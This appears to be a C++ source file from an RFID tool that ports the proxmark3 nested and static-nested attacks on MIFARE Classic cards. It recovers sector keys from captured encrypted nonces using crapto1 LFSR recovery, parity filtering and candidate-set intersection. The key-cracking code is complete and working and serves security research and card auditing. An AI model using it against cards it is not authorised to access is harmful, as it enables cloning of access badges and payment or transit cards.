// MIFARE Classic nested solver -- see nested.h.
//
// Algorithm (plain nested, ports the proxmark3 nested solver in
// client/src/mifare/mifarehost.c; only the algorithm, not proxmark's I/O):
//
//   The tag's target nonce is a deterministic PRNG successor of the reference nonce
//   nt1 that we recovered in clear with the known key. So the clear target nonce is
//       ntp = prng_successor(nt1, dist)
//   but the measured distance jitters by a few PRNG clocks, so we sweep a small window
//   around `dist` and use the 3 encrypted parity bits to lock onto the true offset.
//
//   For the correct ntp, the first keystream word is  ks1 = nt2 ^ ntp, produced while
//   the cipher was clocked with (uid ^ ntp). lfsr_recovery32(ks1, uid ^ ntp) returns
//   every LFSR state consistent with that word; each state sits right after (uid ^ ntp)
//   was shifted in, so rolling that word back yields the initial state = the sector key.
//
//   Each set alone leaves ~2^16 candidate keys; intersecting the candidate sets from
//   two (or more) samples collapses them to the single real key.
#include "signal/nested.h"

#include <cstdlib>
#include <cstdint>
#include <vector>
#include <algorithm>
#include <iterator>

extern "C" {
#include "signal/crapto1/crapto1.h"
}

namespace onyx {
namespace {

// ODD parity of a byte: the bit that makes (8 data bits + parity) odd-weight, exactly
// as MIFARE transmits it. oddparity8(b) = 1 when b has an even number of set bits.
inline uint8_t oddparity8(uint8_t b) {
  b ^= (uint8_t)(b >> 4);
  b ^= (uint8_t)(b >> 2);
  b ^= (uint8_t)(b >> 1);
  return (uint8_t)((b & 1u) ^ 1u);
}

// MIFARE reuses one keystream bit for a byte's parity and the first transmitted bit of
// the next byte, so the parity of nt byte i is encrypted with ks1 bit (24 - 8*(i+1)).
// Given a candidate clear nonce ntp and the encrypted nt2, reconstruct ks1 = nt2 ^ ntp
// and test all 3 transmitted parity bits. True only when every bit matches.
inline bool parity_ok(uint32_t ntp, uint32_t nt2, uint8_t par) {
  uint32_t ks1 = nt2 ^ ntp;
  for (int i = 0; i < 3; ++i) {
    uint8_t clear_byte = (uint8_t)(ntp >> (24 - 8 * i));
    uint8_t ks_bit     = (uint8_t)((ks1 >> (24 - 8 * (i + 1))) & 1u);
    uint8_t expected   = (uint8_t)(oddparity8(clear_byte) ^ ks_bit);
    if (expected != ((par >> i) & 1u)) return false;
  }
  return true;
}

// PRNG distance jitter: how far around the nominal `dist` to sweep for the true nonce.
constexpr int kDistWindow = 8;

// Append every candidate key implied by one clear-nonce guess ntp for this sample.
void collect_keys_for_ntp(uint32_t uid, uint32_t ntp, uint32_t nt2,
                          std::vector<uint64_t>& out) {
  uint32_t ks1 = nt2 ^ ntp;
  struct Crypto1State* s = lfsr_recovery32(ks1, uid ^ ntp);
  if (!s) return;
  for (struct Crypto1State* t = s; t->odd | t->even; ++t) {
    lfsr_rollback_word(t, uid ^ ntp, 0);   // undo the (uid ^ ntp) clock -> initial state
    uint64_t key = 0;
    crypto1_get_lfsr(t, &key);
    out.push_back(key);
  }
  free(s);
}

// All (sorted, de-duplicated) candidate keys from one nested sample: sweep the distance
// window, keep only parity-consistent nonces, and recover keys for each.
void keys_for_set(uint32_t uid, uint32_t dist, const ChNestedSet& set,
                  std::vector<uint64_t>& out) {
  int base = (int)dist;
  for (int d = base - kDistWindow; d <= base + kDistWindow; ++d) {
    if (d < 0) continue;
    uint32_t ntp = prng_successor(set.nt1, (uint32_t)d);
    if (!parity_ok(ntp, set.nt2, set.par)) continue;
    collect_keys_for_ntp(uid, ntp, set.nt2, out);
  }
  std::sort(out.begin(), out.end());
  out.erase(std::unique(out.begin(), out.end()), out.end());
}

} // namespace

int nested_recover(uint32_t uid, uint32_t dist, const ChNestedSet* sets, int nsets,
                   uint64_t* keys_out, int max_keys) {
  if (!sets || nsets < 1 || !keys_out || max_keys < 1) return 0;

  std::vector<uint64_t> cand;
  keys_for_set(uid, dist, sets[0], cand);

  // Intersect with each further sample to collapse toward the unique key.
  for (int i = 1; i < nsets && !cand.empty(); ++i) {
    std::vector<uint64_t> other;
    keys_for_set(uid, dist, sets[i], other);
    std::vector<uint64_t> inter;
    inter.reserve(cand.size() < other.size() ? cand.size() : other.size());
    std::set_intersection(cand.begin(), cand.end(),
                          other.begin(), other.end(),
                          std::back_inserter(inter));
    cand.swap(inter);
  }

  int n = 0;
  for (size_t i = 0; i < cand.size() && n < max_keys; ++i)
    keys_out[n++] = cand[i];
  return n;
}

int static_nested_recover(uint32_t uid, uint8_t keyType, const ChStaticNestedSet* sets,
                          int nsets, uint64_t* keys_out, int max_keys) {
  if (!sets || nsets < 1 || !keys_out || max_keys < 1) return 0;

  // Base PRNG distance from the known static nonce (ChameleonUltra staticnested.c).
  uint32_t dist;
  if (sets[0].nt1 == 0x01200145u) {
    dist = 160;                              // gen1: no loophole, fixed 160
  } else if (sets[0].nt1 == 0x009080A2u) {
    if (keyType == 0x61) dist = 161;         // gen2: KEY_B
    else if (keyType == 0x60) dist = 160;    // gen2: KEY_A
    else return 0;
  } else {
    return 0;                                // unrecognised static nonce
  }

  std::vector<uint64_t> cand;
  for (int i = 0; i < nsets; ++i) {
    uint32_t ntp = prng_successor(sets[i].nt1, dist);
    std::vector<uint64_t> other;
    collect_keys_for_ntp(uid, ntp, sets[i].nt2, other);
    std::sort(other.begin(), other.end());
    other.erase(std::unique(other.begin(), other.end()), other.end());
    dist += 160;                             // next successive nested auth

    if (i == 0) { cand.swap(other); continue; }
    std::vector<uint64_t> inter;
    inter.reserve(cand.size() < other.size() ? cand.size() : other.size());
    std::set_intersection(cand.begin(), cand.end(), other.begin(), other.end(),
                          std::back_inserter(inter));
    cand.swap(inter);
    if (cand.empty()) break;
  }

  int n = 0;
  for (size_t i = 0; i < cand.size() && n < max_keys; ++i)
    keys_out[n++] = cand[i];
  return n;
}

} // namespace onyx
